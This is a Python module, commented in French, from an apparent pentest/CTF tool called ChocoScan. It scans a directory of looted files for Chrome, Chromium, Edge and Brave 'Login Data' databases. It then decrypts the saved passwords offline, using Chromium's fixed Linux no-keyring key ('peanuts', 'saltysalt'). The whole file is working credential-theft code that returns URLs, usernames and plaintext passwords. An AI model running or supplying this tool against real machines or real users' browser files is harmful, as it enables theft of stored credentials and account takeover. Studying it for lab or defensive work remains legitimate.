"""
Déchiffrement hors ligne des mots de passe Chrome/Chromium/Edge/Brave rapatriés (fichier SQLite
« Login Data »), limité au cas où le navigateur tournait sous Linux SANS trousseau de bureau
déverrouillé (serveur, conteneur, VM minimale — le cas fréquent d'une machine HTB/CTF) : dans ce
cas précis, Chromium ne dérive pas sa clé de la session (os_crypt_linux.cc, fonction
`OSCrypt::GetEncryptionKey`) : il retombe sur un mot de passe FIXE et public ("peanuts"), dérivé en
clé AES-128 par PBKDF2-HMAC-SHA1 (sel "saltysalt", 1 itération, IV fixe = 16 espaces) — entièrement
déchiffrable hors ligne avec juste le fichier, comme un profil Firefox.

Hors sujet, volontairement, et pour la même raison à chaque fois — accès RÉEL et EN DIRECT à la
machine cible nécessaire, pas juste rapatrier un fichier une fois (architecture différente de
celle de ChocoScan) :
- Windows : la clé vit dans DPAPI (liée à la session utilisateur Windows). Chrome 127+ ajoute en
  plus l'« App-Bound Encryption » (préfixe `v20`), encore plus verrouillée à la machine.
  SharpChrome/Mimikatz existent déjà pour ce cas, ChocoScan ne les réimplémente pas.
- macOS : la clé vit dans le trousseau (Keychain), protégée par son propre mot de passe.
- Linux AVEC un trousseau de bureau déverrouillé (libsecret/GNOME Keyring, KWallet) : la clé vit
  dans ce trousseau (préfixe `v11`), pas dans le fichier.

Le préfixe `v10` (3 octets) en tête de `password_value` ne suffit PAS à lui seul à distinguer le
cas Linux-sans-trousseau visé ici du cas Windows (AES-256-GCM) ou macOS (même AES-128-CBC, mais
mot de passe Keychain au lieu de "peanuts") : les trois l'utilisent. En pratique, ça n'a pas
d'importance : un déchiffrement AES-128-CBC avec la mauvaise clé, ou sur un chiffré AES-GCM
(structure différente), ne retombe presque jamais sur un padding PKCS7 valide — l'échec du
dépaddage détecte donc fiablement « ce n'est pas le cas visé ici », sans avoir besoin de deviner
l'OS d'origine. `v11` et `v20` sont reconnus et rejetés explicitement, avec un message plus précis.

Constantes vérifiées dans le code source de Chromium (`components/os_crypt/sync/os_crypt_linux.cc`)
via sa réimplémentation Rust `chromium-crypto`, qui les documente clairement (PASSWORD_V10 =
"peanuts", K_SALT = "saltysalt", K_ENCRYPTION_ITERATIONS = 1, IV = 16 espaces) ; schéma de la table
`logins` vérifié dans les dumps de test du dépôt Chromium (`login_db_v43.sql`, colonnes
`origin_url` / `username_value` / `password_value`).
"""

from __future__ import annotations

import sqlite3
from pathlib import Path

from cryptography.hazmat.primitives import hashes, padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

from chocoscan.workspace import shown_name

MAX_FILE = 64 * 1024 * 1024
_PASSWORD = b"peanuts"
_SALT = b"saltysalt"
_IV = b" " * 16   # 16 espaces (0x20) : IV fixe, pas aléatoire — faiblesse connue et documentée de ce schéma


class UnrecognizedFile(ValueError):
    """Fichier pas reconnu comme un « Login Data » Chrome/Chromium/Edge/Brave exploitable."""


class UnsupportedSecret(ValueError):
    """Entrée chiffrée avec un schéma qui a besoin d'un accès en direct à la machine cible
    (DPAPI Windows, Keychain macOS, ou trousseau Linux déverrouillé) — voir le docstring du module."""


def _derive_key() -> bytes:
    kdf = PBKDF2HMAC(algorithm=hashes.SHA1(), length=16, salt=_SALT, iterations=1)
    return kdf.derive(_PASSWORD)


def classify(path: Path) -> str | None:
    """Reconnaît un fichier « Login Data » par son CONTENU (comme nsscrypt.classify pour
    Firefox) : un doublon renommé par le butin est reconnu pareil que l'original. Renvoie
    "chrome_login_data", ou None."""
    try:
        if not path.is_file() or path.stat().st_size > MAX_FILE:
            return None
        with path.open("rb") as f:
            if f.read(16) != b"SQLite format 3\x00":
                return None
        conn = sqlite3.connect(str(path))
        try:
            cols = {str(r[1]).lower() for r in conn.execute("PRAGMA table_info(logins)")}
        finally:
            conn.close()
    except (OSError, sqlite3.Error, UnicodeError):      # UnicodeError : le message de SQLite cite des octets abîmés
        return None
    return "chrome_login_data" if {"origin_url", "username_value", "password_value"} <= cols else None


def scan_loot(loot_dir: Path) -> list[str]:
    """Fichiers du butin reconnus comme un « Login Data » Chrome/Chromium (par leur CONTENU — un
    doublon renommé est reconnu pareil que l'original), chemins relatifs au butin."""
    if not loot_dir.is_dir():
        return []
    return [shown_name(p.relative_to(loot_dir).as_posix()) for p in sorted(loot_dir.rglob("*"))
            if p.is_file() and not p.is_symlink() and classify(p) == "chrome_login_data"]


def decrypt_value(blob: bytes) -> str:
    """Déchiffre un `password_value` brut (le contenu de la colonne BLOB). Lève `UnsupportedSecret`
    si ce n'est pas (ou probablement pas) le schéma Linux-sans-trousseau visé ici."""
    if not blob:
        return ""
    prefix = bytes(blob[:3])
    if prefix == b"v11":
        raise UnsupportedSecret(
            "chiffré via un trousseau Linux (libsecret/KWallet) déverrouillé : "
            "la clé ne vit pas dans ce fichier, accès direct à la machine nécessaire")
    if prefix == b"v20":
        raise UnsupportedSecret(
            "chiffré via l'App-Bound Encryption de Chrome sur Windows (Chrome 127+) : "
            "accès direct à la machine nécessaire")
    if prefix != b"v10":
        raise UnsupportedSecret("format de chiffrement non reconnu (ni v10, v11, ni v20)")
    cipher = Cipher(algorithms.AES(_derive_key()), modes.CBC(_IV))
    dec = cipher.decryptor()
    try:
        padded = dec.update(bytes(blob[3:])) + dec.finalize()
        unpadder = padding.PKCS7(128).unpadder()
        raw = unpadder.update(padded) + unpadder.finalize()
    except ValueError as e:
        raise UnsupportedSecret(
            "déchiffrement impossible avec la clé fixe Linux (probablement chiffré sous Windows "
            "ou macOS, ou par un trousseau Linux déverrouillé — accès direct à la machine "
            "nécessaire dans ces cas)") from e
    return raw.decode("utf-8", "replace")


def decrypt_profile(path: Path) -> list[dict]:
    """Déchiffre les identifiants d'un fichier « Login Data » Chrome/Chromium/Edge/Brave :
    `[{url, user, password}]`, ou `[{url, user, error}]` pour une entrée hors du schéma
    Linux-sans-trousseau géré ici (ne bloque pas les autres entrées). Lève `UnrecognizedFile` si
    le fichier n'est pas un « Login Data » reconnu."""
    if classify(path) != "chrome_login_data":
        raise UnrecognizedFile(f"{path.name} n'est pas un fichier Login Data Chrome/Chromium reconnu")
    conn = sqlite3.connect(str(path))
    try:
        conn.text_factory = lambda raw: raw.decode("utf-8", "replace")
        rows = conn.execute("SELECT CAST(origin_url AS TEXT), CAST(username_value AS TEXT), "
                            "CAST(password_value AS BLOB) FROM logins").fetchall()
    except (sqlite3.Error, UnicodeError) as e:
        raise UnrecognizedFile(f"{path.name} : base SQLite abîmée, récupère de nouveau le fichier ({e})") from e
    finally:
        conn.close()
    out: list[dict] = []
    for raw_url, raw_user, blob in rows:
        url, user = raw_url or "", raw_user or ""
        try:
            secret = decrypt_value(blob or b"")
        except UnsupportedSecret as e:
            out.append({"url": url, "user": user, "error": str(e)})
            continue
        out.append({"url": url, "user": user, "password": secret})
    return out
